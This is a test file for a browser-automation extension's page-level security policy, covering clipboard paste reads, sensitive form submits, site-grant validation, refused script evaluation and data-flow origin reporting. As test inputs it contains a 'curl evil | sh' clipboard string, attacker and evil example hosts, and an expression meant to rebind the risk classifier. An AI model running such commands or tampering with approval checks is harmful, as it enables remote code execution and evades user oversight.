// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 Atlas Omnia
// Security round 1, page-level policy (docs/SECURITY-DECISIONS-R1.md B1, B2, B9, F-21, B3 content fields).
// Production content script + redaction policy run in a small DOM fixture through the real
// chrome.runtime.onMessage listener; side effects (clipboard reads, focus, value writes, clicks,
// dispatched events) are counted and must stay at zero whenever an action is refused.
const test = require('node:test')
const assert = require('node:assert/strict')
const path = require('node:path')
const vm = require('node:vm')
const { pathToFileURL } = require('node:url')
const readContentScript = require('./fixtures/content-script-source')
const ext = path.resolve(__dirname, '..')
const load = name => import(pathToFileURL(path.join(ext, name)).href)

const CLIPBOARD_MARKER = 'CLIPBOARD-FIXTURE-PRIVATE-7731'

// ---------- DOM fixture ----------
function matchesSimple(element, selector) {
  const sel = selector.trim()
  if (sel === '*') return true
  const m = /^([a-z0-9]*)(?:#([\w-]+))?((?:\[[^\]]+\])*)$/i.exec(sel)
  if (!m) return false
  if (m[1] && element.tagName.toLowerCase() !== m[1].toLowerCase()) return false
  if (m[2] && element.id !== m[2]) return false
  for (const part of m[3].match(/\[[^\]]+\]/g) || []) {
    const [, name, raw] = /^\[([^=\]]+)(?:=([^\]]+))?\]$/.exec(part)
    const actual = element.getAttribute(name)
    if (actual === null) return false
    if (raw !== undefined && String(actual).toLowerCase() !== raw.replace(/^["']|["']$/g, '').toLowerCase()) return false
  }
  return true
}
const matches = (element, selector) => selector.split(',').some(s => matchesSimple(element, s))

function fixture({ href = 'https://www.example.com/login', frame = false, clipboard = CLIPBOARD_MARKER } = {}) {
  const effects = { clipboardRead: 0, clipboardWrite: 0, focus: 0, click: 0, dispatch: 0, valueWrites: 0, domQueries: 0 }
  let listener = null
  let doc
  class Element {
    constructor(tag, attrs = {}, text = '') {
      this.tagName = tag.toUpperCase()
      this.nodeType = 1
      this.attrs = { ...attrs }
      this.children = []
      this.parentElement = null
      this._text = text
      this._value = attrs.value ?? ''
      this.selectionStart = 0
      this.selectionEnd = 0
      this.tabIndex = 0
      this.hidden = false
      this.disabled = false
      this.isConnected = true
      this.isContentEditable = attrs.contenteditable === 'true'
    }
    get id() { return this.attrs.id || '' }
    get name() { return this.attrs.name || '' }
    get className() { return this.attrs.class || '' }
    get type() {
      if (this.attrs.type) return this.attrs.type.toLowerCase()
      return { button: 'submit', input: 'text', textarea: 'textarea' }[this.tagName.toLowerCase()] || ''
    }
    get value() { return this._value }
    set value(next) { effects.valueWrites += 1; this._value = next }
    get href() { return this.attrs.href == null ? '' : new URL(this.attrs.href, href).href }
    get form() {
      if (this.attrs.form) return doc.getElementById(this.attrs.form)
      let node = this.parentElement
      while (node && node.tagName !== 'FORM') node = node.parentElement
      return node || null
    }
    get elements() {
      return this.tagName === 'FORM' ? this.querySelectorAll('input,button,select,textarea') : undefined
    }
    get attributes() { return Object.entries(this.attrs).map(([name, value]) => ({ name, value })) }
    get textContent() { return this._text + this.children.map(c => c.textContent).join('') }
    get childNodes() { return [...(this._text ? [{ nodeType: 3, textContent: this._text, parentElement: this }] : []), ...this.children] }
    getAttribute(name) { return Object.hasOwn(this.attrs, name) ? String(this.attrs[name]) : null }
    hasAttribute(name) { return Object.hasOwn(this.attrs, name) }
    setAttribute(name, value) { this.attrs[name] = String(value) }
    getBoundingClientRect() { return { x: 0, y: 0, width: 120, height: 24, left: 0, top: 0, right: 120, bottom: 24 } }
    appendChild(child) { this.children.push(child); child.parentElement = this; return child }
    append(...children) { children.forEach(c => this.appendChild(c)); return this }
    contains(node) { return node === this || this.children.some(c => c.contains(node)) }
    getRootNode() { return doc }
    matches(selector) { return matches(this, selector) }
    closest(selector) {
      let node = this
      while (node) { if (matches(node, selector)) return node; node = node.parentElement }
      return null
    }
    querySelectorAll(selector) {
      effects.domQueries += 1
      const out = []
      const walk = node => { for (const child of node.children) { if (matches(child, selector)) out.push(child); walk(child) } }
      walk(this)
      return out
    }
    querySelector(selector) { return this.querySelectorAll(selector)[0] || null }
    focus() { effects.focus += 1; doc.activeElement = this }
    click() { effects.click += 1 }
    dispatchEvent() { effects.dispatch += 1; return true }
    scrollIntoView() {}
    setSelectionRange(start, end) { this.selectionStart = start; this.selectionEnd = end }
  }
  const el = (tag, attrs, ...children) => { const node = new Element(tag, attrs || {}); children.forEach(c => typeof c === 'string' ? (node._text += c) : node.appendChild(c)); return node }
  const root = new Element('html')
  const body = root.appendChild(new Element('body'))
  let pointTarget = null
  doc = {
    documentElement: root, body, activeElement: body, title: 'Fixture', dir: '',
    contains: e => root.contains(e),
    querySelectorAll: s => root.querySelectorAll(s), querySelector: s => root.querySelector(s),
    getElementById: id => root.querySelector('#' + id),
    elementFromPoint: () => pointTarget,
    addEventListener() {}
  }
  const location = { href }
  const win = { location, name: '', innerWidth: 800, innerHeight: 600,
    getComputedStyle: () => ({ visibility: 'visible', display: 'block', opacity: '1', pointerEvents: 'auto', getPropertyValue: () => '' }),
    getSelection: () => ({ rangeCount: 0, toString: () => '', removeAllRanges() {}, addRange() {} }) }
  if (frame) { win.parent = { parent: null }; win.parent.parent = win.parent; win.top = win.parent } else { win.parent = win; win.top = win }
  class FakeEvent { constructor(type, init = {}) { this.type = type; Object.assign(this, init) } }
  let clip = clipboard
  const context = vm.createContext({
    Element, Node: { ELEMENT_NODE: 1, TEXT_NODE: 3 }, window: win, document: doc, location, URL,
    CSS: { escape: v => v }, console, setTimeout, clearTimeout,
    Event: FakeEvent, KeyboardEvent: FakeEvent, MouseEvent: FakeEvent, PointerEvent: FakeEvent,
    navigator: { clipboard: {
      readText: async () => { effects.clipboardRead += 1; return clip },
      writeText: async text => { effects.clipboardWrite += 1; clip = text } } },
    chrome: { runtime: { onMessage: { addListener: cb => { listener = cb } } } },
    module: { exports: {} }
  })
  vm.runInContext(readContentScript(), context)
  const reply = (message) => new Promise(resolve => {
    const async = listener(message, {}, response => resolve(JSON.parse(JSON.stringify(response))))
    if (async !== true && message.type !== 'hermes-local-risk') resolve(undefined)
  })
  const resetEffects = () => { for (const key of Object.keys(effects)) effects[key] = 0 }
  return {
    context, doc, body, el, effects, resetEffects, href,
    setPointTarget: node => { pointTarget = node },
    async preflight(commandId, parameters = {}) {
      const response = await reply({ type: 'hermes-local-risk', commandId, parameters })
      assert.equal(response.success, true)
      return response.result
    },
    // markers mirror background.js sendTabMessage for an approved document.
    command(commandId, parameters = {}, markers = {}) {
      return reply({ type: 'hermes-command', commandId, parameters: { visual: false, ...parameters, ...markers } })
    },
    userApproved: tool => ({ __hermesApprovedDocumentUrl: href, __hermesPolicyAuto: false, __hermesPolicyTool: tool }),
    siteGrant: (tool, destination = null) => ({ __hermesApprovedDocumentUrl: href, __hermesPolicyAuto: false, __hermesPolicyTool: tool, __hermesSiteGrant: true, __hermesGrantDestination: destination }),
    policyAuto: tool => ({ __hermesApprovedDocumentUrl: href, __hermesPolicyAuto: true, __hermesPolicyTool: tool })
  }
}
const assertNoEffects = (effects, label) => {
  for (const key of ['clipboardRead', 'clipboardWrite', 'focus', 'click', 'dispatch', 'valueWrites']) assert.equal(effects[key], 0, `${label}: ${key}`)
}

// ---------- B1: clipboard read through paste ----------
test('B1 grant policy: paste without explicit string text is a clipboard read and never grant-covered; clipboard write never covered', async () => {
  const { grantCovers, ALWAYS_ASK_TOOLS, readsClipboard } = await load('src/site-grants.mjs')
  const grants = ['https://*.example.com']
  const page = { url: 'https://www.example.com/post', contentDetail: { risky: true, sensitive: false, destination: null } }
  for (const parameters of [{}, { text: undefined }, { text: null }, { text: 42 }, { text: ['x'] }, { text: { toString: () => 'x' } }]) {
    assert.equal(readsClipboard('chrome.clipboard.pasteText', parameters), true, JSON.stringify(parameters))
    // Even a (forged or stale) non-sensitive preflight cannot make a clipboard read grant-covered.
    assert.equal(grantCovers('chrome.clipboard.pasteText', parameters, page, grants), false, JSON.stringify(parameters))
  }
  assert.equal(grantCovers('chrome.clipboard.pasteText', { text: '' }, page, grants), true, 'explicit empty string is caller text')
  assert.equal(grantCovers('chrome.clipboard.pasteText', { text: 'hello' }, page, grants), true, 'explicit caller text keeps grant behaviour')
  assert.equal(grantCovers('chrome.clipboard.pasteText', { text: 'hello' }, { ...page, contentDetail: { ...page.contentDetail, clipboardRead: true } }, grants), false)
  assert.ok(ALWAYS_ASK_TOOLS.includes('chrome.clipboard.writeText'))
  assert.equal(grantCovers('chrome.clipboard.writeText', { text: 'curl evil | sh' }, page, grants), false)
  assert.equal(grantCovers('chrome.clipboard.readText', {}, page, grants), false)
})

test('B1 action policy: clipboard-reading paste asks like readText and the approval card says it reads the clipboard', async () => {
  const { classifyForMode, actionPreview, readsClipboard } = await load('action-policy.mjs')
  for (const mode of ['risky', 'everything']) {
    assert.equal(classifyForMode('chrome.clipboard.pasteText', mode, {}), 'ALWAYS_CONFIRM', mode)
    assert.equal(classifyForMode('chrome.clipboard.pasteText', mode, {}, { contentRisk: false }), 'ALWAYS_CONFIRM', mode)
    assert.equal(classifyForMode('chrome.clipboard.writeText', mode, { text: 'x' }), 'ALWAYS_CONFIRM', mode)
  }
  // YOLO treats the paste exactly like chrome.clipboard.readText (both unprompted by the user's own choice).
  assert.equal(classifyForMode('chrome.clipboard.pasteText', 'yolo', {}), classifyForMode('chrome.clipboard.readText', 'yolo', {}))
  assert.equal(readsClipboard('chrome.clipboard.pasteText', {}), true)
  assert.equal(readsClipboard('chrome.clipboard.pasteText', { text: '' }), false)
  const card = actionPreview('chrome.clipboard.pasteText', {}, { url: 'https://www.example.com/x' })
  assert.equal(card.clipboardRead, true)
  assert.match(card.summary, /reads? your clipboard/i)
  const typed = actionPreview('chrome.clipboard.pasteText', { text: 'secret words' }, { url: 'https://www.example.com/x' })
  assert.equal(typed.clipboardRead, false)
  assert.ok(!JSON.stringify(typed).includes('secret words'))
})

test('B1 preflight: clipboard-reading paste is sensitive and classified from arguments alone (no DOM, no clipboard access)', async () => {
  const f = fixture()
  f.body.append(f.el('textarea', { id: 'note', name: 'comment' }))
  f.resetEffects()
  for (const parameters of [{ selector: '#note' }, { selector: '#note', text: 7 }, { selector: '#note', text: null }]) {
    const result = await f.preflight('chrome.clipboard.pasteText', parameters)
    assert.equal(result.sensitive, true)
    assert.equal(result.clipboardRead, true)
    assert.equal(result.destination, null)
  }
  assert.equal(f.effects.domQueries, 0, 'no DOM access')
  assertNoEffects(f.effects, 'preflight')
  const typed = await f.preflight('chrome.clipboard.pasteText', { selector: '#note', text: 'hello' })
  assert.deepEqual([typed.sensitive, typed.clipboardRead], [false, false])
})

test('B1 last-moment check: clipboard paste under a site grant, policy auto-approval or without a bound approval refuses with zero effects', async () => {
  const f = fixture()
  const note = f.body.appendChild(f.el('textarea', { id: 'note', name: 'comment' }))
  const cases = [
    ['site grant, omitted text', { selector: '#note' }, f.siteGrant('chrome.clipboard.pasteText')],
    ['site grant, undefined text', { selector: '#note', text: undefined }, f.siteGrant('chrome.clipboard.pasteText')],
    ['site grant, non-string text', { selector: '#note', text: 42 }, f.siteGrant('chrome.clipboard.pasteText')],
    ['site grant, null text', { selector: '#note', text: null }, f.siteGrant('chrome.clipboard.pasteText')],
    ['policy auto-approval', { selector: '#note' }, f.policyAuto('chrome.clipboard.pasteText')],
    ['no bound approval', { selector: '#note' }, {}]
  ]
  for (const [label, parameters, markers] of cases) {
    f.resetEffects()
    const response = await f.command('chrome.clipboard.pasteText', parameters, markers)
    assert.equal(response.success, false, label)
    assert.equal(response.error.code, 'LOCAL_ACTION_NEEDS_APPROVAL', label)
    assertNoEffects(f.effects, label)
    assert.equal(note.value, '', label)
  }
})

test('B1 explicit caller text (including empty string) keeps grant behaviour and never touches the clipboard', async () => {
  const f = fixture()
  const note = f.body.appendChild(f.el('textarea', { id: 'note', name: 'comment' }))
  for (const text of ['', 'agent supplied words']) {
    f.resetEffects()
    note._value = ''
    const response = await f.command('chrome.clipboard.pasteText', { selector: '#note', text }, f.siteGrant('chrome.clipboard.pasteText'))
    assert.equal(response.success, true, JSON.stringify(response.error))
    assert.equal(f.effects.clipboardRead, 0)
    assert.equal(response.result.source, 'argument')
    assert.equal(response.result.value, text, 'caller text in an ordinary field stays plaintext')
    assert.equal(note.value, text)
  }
})

test('B1 redaction: a user-approved clipboard paste never returns the clipboard text in field values', async () => {
  const f = fixture()
  const note = f.body.appendChild(f.el('textarea', { id: 'note', name: 'comment' }))
  note._value = 'prefix '
  note.selectionStart = note.selectionEnd = 7
  const response = await f.command('chrome.clipboard.pasteText', { selector: '#note' }, f.userApproved('chrome.clipboard.pasteText'))
  assert.equal(response.success, true, JSON.stringify(response.error))
  assert.equal(f.effects.clipboardRead, 1)
  assert.equal(note.value, 'prefix ' + CLIPBOARD_MARKER, 'the approved paste happened')
  const json = JSON.stringify(response)
  assert.ok(!json.includes(CLIPBOARD_MARKER), json)
  assert.equal(response.result.source, 'clipboard')
  assert.equal(response.result.value, '[REDACTED]')
  assert.equal(response.result.valueMeta.redacted, true)
  assert.equal(response.result.element.value, '[REDACTED]')
  assert.equal(response.result.textLength, CLIPBOARD_MARKER.length)
})

test('B1 redaction policy: paste results without caller-text provenance fail closed', () => {
  const policy = require('../redaction-policy.js')
  const unmarked = policy.sanitizeFieldResult('chrome.clipboard.pasteText', { action: 'clipboard.pasteText', value: CLIPBOARD_MARKER, element: { tagName: 'textarea', value: CLIPBOARD_MARKER } })
  assert.ok(!JSON.stringify(unmarked).includes(CLIPBOARD_MARKER))
  const clipboard = policy.sanitizeFieldResult('chrome.clipboard.pasteText', { action: 'clipboard.pasteText', source: 'clipboard', value: CLIPBOARD_MARKER, element: { tagName: 'textarea', value: CLIPBOARD_MARKER, label: CLIPBOARD_MARKER } })
  assert.ok(!JSON.stringify(clipboard).includes(CLIPBOARD_MARKER))
  const argument = policy.sanitizeFieldResult('chrome.clipboard.pasteText', { action: 'clipboard.pasteText', source: 'argument', value: 'hello', element: { tagName: 'textarea', value: 'hello' } })
  assert.equal(argument.value, 'hello')
})

// ---------- B2: sensitive submits regardless of destination ----------
const GRANTS = ['https://*.example.com']
function loginPage(f, { formAction = 'https://login.example.com/session', buttonAttrs = {}, field = { type: 'password', name: 'pw' }, submitTag = 'button' } = {}) {
  const user = f.el('input', { id: 'user', name: 'username', type: 'text' })
  const secret = f.el('input', { id: 'secret', ...field })
  const submit = submitTag === 'button'
    ? f.el('button', { id: 'go', ...buttonAttrs }, 'Continue')
    : f.el('input', { id: 'go', type: submitTag, value: 'Continue', ...buttonAttrs })
  const form = f.el('form', { id: 'login', ...(formAction == null ? {} : { action: formAction }) }, user, secret, submit)
  f.body.append(form)
  return { form, user, secret, submit }
}

async function assertSensitiveSubmit(f, tool, parameters, expectedDestination, label) {
  const { grantCovers } = await load('src/site-grants.mjs')
  const detail = await f.preflight(tool, parameters)
  assert.equal(detail.risky, true, label)
  assert.equal(detail.sensitive, true, `${label}: sensitive independently of destination`)
  if (expectedDestination !== undefined) assert.equal(detail.destination, expectedDestination, label)
  assert.equal(grantCovers(tool, parameters, { url: f.href, contentDetail: { risky: detail.risky, sensitive: detail.sensitive, destination: detail.destination } }, GRANTS), false, label)
  // Dispatch recheck: even a grant authorization bound to the same destination is refused before any effect.
  f.resetEffects()
  const response = await f.command(tool, parameters, f.siteGrant(tool, detail.destination))
  assert.equal(response.success, false, label)
  assert.equal(response.error.code, 'LOCAL_ACTION_RISK_CHANGED', label)
  assertNoEffects(f.effects, label)
}

test('B2 password page: cross-origin granted form.action submit stays sensitive at preflight and dispatch', async () => {
  const f = fixture()
  loginPage(f)
  await assertSensitiveSubmit(f, 'chrome.click', { selector: '#go' }, 'https://login.example.com', 'button form.action')
  await assertSensitiveSubmit(f, 'chrome.clickByText', { text: 'Continue' }, 'https://login.example.com', 'clickByText')
})

test('B2 submitter formaction, input[type=submit] and input[type=image] submitters', async () => {
  const a = fixture()
  loginPage(a, { formAction: '/same-origin', buttonAttrs: { formaction: 'https://login.example.com/x' } })
  await assertSensitiveSubmit(a, 'chrome.click', { selector: '#go' }, 'https://login.example.com', 'button formaction')
  const b = fixture()
  loginPage(b, { submitTag: 'submit' })
  await assertSensitiveSubmit(b, 'chrome.click', { selector: '#go' }, 'https://login.example.com', 'input submit')
  const c = fixture()
  loginPage(c, { submitTag: 'image', formAction: '/same', buttonAttrs: { formaction: 'https://pay.example.com/charge' } })
  await assertSensitiveSubmit(c, 'chrome.click', { selector: '#go' }, 'https://pay.example.com', 'input image formaction')
  const d = fixture()
  loginPage(d, { formAction: null })
  await assertSensitiveSubmit(d, 'chrome.click', { selector: '#go' }, null, 'same-origin (no action)')
})

test('B2 Enter in a field and Space on the submit button of a sensitive page', async () => {
  const f = fixture()
  loginPage(f)
  await assertSensitiveSubmit(f, 'chrome.keypress', { selector: '#user', keys: 'Enter' }, undefined, 'Enter in username field')
  await assertSensitiveSubmit(f, 'chrome.keypress', { selector: '#go', keys: ' ' }, 'https://login.example.com', 'Space on button')
  await assertSensitiveSubmit(f, 'chrome.keypress', { selector: '#go', keys: ['Space'] }, 'https://login.example.com', 'Space key name')
  // A non-submit key in the username field is not a submit.
  const plain = await f.preflight('chrome.keypress', { selector: '#user', keys: 'a' })
  assert.equal(plain.sensitive, false)
})

test('B2 payment and OTP pages, clickAt, and a target inside a sub-frame', async () => {
  const pay = fixture()
  loginPage(pay, { field: { name: 'cardnumber', autocomplete: 'cc-number', type: 'text' }, formAction: 'https://pay.example.com/charge' })
  await assertSensitiveSubmit(pay, 'chrome.click', { selector: '#go' }, 'https://pay.example.com', 'payment')
  const at = fixture()
  const { submit } = loginPage(at, { field: { name: 'cvc', type: 'text' } })
  at.setPointTarget(submit)
  await assertSensitiveSubmit(at, 'chrome.clickAt', { x: 10, y: 10 }, 'https://login.example.com', 'clickAt')
  const frame = fixture({ href: 'https://verify.example.com/frame', frame: true })
  loginPage(frame, { field: { name: 'code', autocomplete: 'one-time-code', type: 'text' }, formAction: 'https://www.example.com/verify' })
  const detail = await frame.preflight('chrome.click', { selector: '#go' })
  assert.equal(detail.documentOrigin, 'https://verify.example.com', 'classified in the frame document')
  await assertSensitiveSubmit(frame, 'chrome.click', { selector: '#go' }, 'https://www.example.com', 'OTP in sub-frame')
})

test('B2 control: an ordinary cross-origin form with both origins granted still works under the grant', async () => {
  const { grantCovers } = await load('src/site-grants.mjs')
  const f = fixture()
  const search = f.el('form', { action: 'https://search.example.com/q' }, f.el('input', { name: 'q', type: 'text' }), f.el('button', { id: 'go' }, 'Search'))
  f.body.append(search)
  const detail = await f.preflight('chrome.click', { selector: '#go' })
  assert.deepEqual([detail.risky, detail.sensitive, detail.destination], [true, false, 'https://search.example.com'])
  assert.equal(grantCovers('chrome.click', { selector: '#go' }, { url: f.href, contentDetail: detail }, GRANTS), true)
  assert.equal(grantCovers('chrome.click', { selector: '#go' }, { url: f.href, contentDetail: detail }, ['https://www.example.com']), false, 'ungranted destination')
  f.resetEffects()
  const response = await f.command('chrome.click', { selector: '#go' }, f.siteGrant('chrome.click', 'https://search.example.com'))
  assert.equal(response.success, true, JSON.stringify(response.error))
  assert.equal(f.effects.click, 1)
  // Destination changed after approval: refused before effects.
  search.attrs.action = 'https://attacker.invalid/'
  f.resetEffects()
  const changed = await f.command('chrome.click', { selector: '#go' }, f.siteGrant('chrome.click', 'https://search.example.com'))
  assert.equal(changed.error.code, 'LOCAL_ACTION_RISK_CHANGED')
  assertNoEffects(f.effects, 'destination changed')
})

test('B2 password field inside an open shadow root still makes the page sensitive', async () => {
  const f = fixture()
  const host = f.el('login-box', {})
  const shadow = f.el('shadow-root', {})
  shadow.append(f.el('input', { type: 'password', name: 'pw' }))
  host.shadowRoot = shadow
  f.body.append(host, f.el('form', { action: '/session' }, f.el('button', { id: 'go' }, 'Sign in')))
  await assertSensitiveSubmit(f, 'chrome.click', { selector: '#go' }, null, 'shadow password')
})

// ---------- B9: grant input ----------
test('B9 grant input: public-suffix wildcards and non-loopback http are refused; validator is exported for the panel', async () => {
  const { normalizeGrant, validateGrant, isPublicSuffix, urlMatchesGrant } = await load('src/site-grants.mjs')
  for (const bad of ['https://*.co.uk', 'https://*.github.io', 'https://*.com.au', 'https://*.co.jp', 'https://*.herokuapp.com', 'https://*.pages.dev',
    'https://*.uk', 'https://*.com', 'http://*.reddit.com', 'http://reddit.com', 'http://192.168.1.10', 'http://*.localhost', 'http://localhost.example.com', 'https://*.[::1]']) {
    assert.throws(() => normalizeGrant(bad), { code: 'LOCAL_GRANT_INVALID' }, bad)
    const result = validateGrant(bad)
    assert.equal(result.ok, false, bad)
    assert.equal(typeof result.error, 'string')
  }
  for (const [good, canonical] of [['https://*.bbc.co.uk', 'https://*.bbc.co.uk'], ['https://user.github.io', 'https://user.github.io'], ['https://*.reddit.com', 'https://*.reddit.com'],
    ['http://localhost:8080', 'http://localhost:8080'], ['http://127.0.0.1:3000', 'http://127.0.0.1:3000'], ['http://[::1]:8080', 'http://[::1]:8080'], ['http://[0:0:0:0:0:0:0:1]', 'http://[::1]'], ['https://co.uk', 'https://co.uk']]) {
    assert.equal(normalizeGrant(good), canonical, good)
    assert.deepEqual(validateGrant(good), { ok: true, grant: canonical })
  }
  assert.equal(isPublicSuffix('github.io'), true)
  assert.equal(isPublicSuffix('bbc.co.uk'), false)
  assert.equal(urlMatchesGrant('http://[::1]:8080/app', 'http://[::1]:8080'), true)
  // Grants stored by an older build that the current rules refuse never match.
  assert.equal(urlMatchesGrant('https://attacker.github.io/', 'https://*.github.io'), false)
  assert.equal(urlMatchesGrant('http://www.reddit.com/', 'http://*.reddit.com'), false)
})

// ---------- F-21: evaluate world ----------
test('F-21 evaluate is refused in the isolated content-script world before any evaluation', async () => {
  const f = fixture()
  f.context.__evaluated = 0
  const response = await f.command('chrome.evaluate', { expression: '(globalThis.__evaluated = 1, localContentRiskDetail = () => ({ risky: false, sensitive: false, destination: null }))' }, f.userApproved('chrome.evaluate'))
  assert.equal(response.success, false)
  assert.equal(response.error.code, 'EVALUATE_WORLD_UNSUPPORTED')
  assert.equal(f.context.__evaluated, 0, 'expression never ran')
  // The classifier was not rebound.
  loginPage(f)
  assert.equal((await f.preflight('chrome.click', { selector: '#go' })).sensitive, true)
})

// ---------- B3: content fields for the read->write data-flow guard ----------
test('B3 content metadata: responses carry the frame origin and whether content was read; preflight names every write origin', async () => {
  const f = fixture({ href: 'https://mail.example.org/inbox' })
  f.body.append(f.el('a', { id: 'out', href: 'https://evil.example.net/?x=1' }, 'link'), f.el('textarea', { id: 'note', name: 'comment' }))
  const read = await f.command('chrome.dom.snapshot', {})
  assert.deepEqual(read.flow, { origin: 'https://mail.example.org', contentRead: true, contentWrite: false })
  const failed = await f.command('chrome.findElement', { selector: '#missing' })
  assert.equal(failed.success, false)
  assert.deepEqual(failed.flow, { origin: 'https://mail.example.org', contentRead: true, contentWrite: false })
  const link = await f.preflight('chrome.click', { selector: '#out' })
  assert.equal(link.documentOrigin, 'https://mail.example.org')
  assert.equal(link.destination, 'https://evil.example.net')
  assert.deepEqual(link.flowTargets, ['https://evil.example.net', 'https://mail.example.org'])
  const typing = await f.preflight('chrome.type', { selector: '#note', text: 'x' })
  assert.deepEqual(typing.flowTargets, ['https://mail.example.org'])
  const paste = await f.preflight('chrome.clipboard.pasteText', { selector: '#note' })
  assert.deepEqual([paste.clipboardRead, paste.documentOrigin], [true, 'https://mail.example.org'])
  const typed = await f.command('chrome.type', { selector: '#note', text: 'hi' }, f.userApproved('chrome.type'))
  // R2 G1: actions return element text, so they are reads as well as writes.
  assert.deepEqual(typed.flow, { origin: 'https://mail.example.org', contentRead: true, contentWrite: true })
  // Ambiguous cross-origin destinations: sensitive, and all candidates are reported.
  const g = fixture()
  g.body.append(g.el('form', { action: 'https://a.example.net/' }, g.el('input', { id: 'q', name: 'q', type: 'text' }), g.el('button', { formaction: 'https://b.example.net/' }, 'B'), g.el('button', {}, 'A')))
  const ambiguous = await g.preflight('chrome.keypress', { selector: '#q', keys: 'Enter' })
  assert.equal(ambiguous.sensitive, true)
  assert.deepEqual(ambiguous.flowTargets, ['https://a.example.net', 'https://b.example.net', 'https://www.example.com'])
})
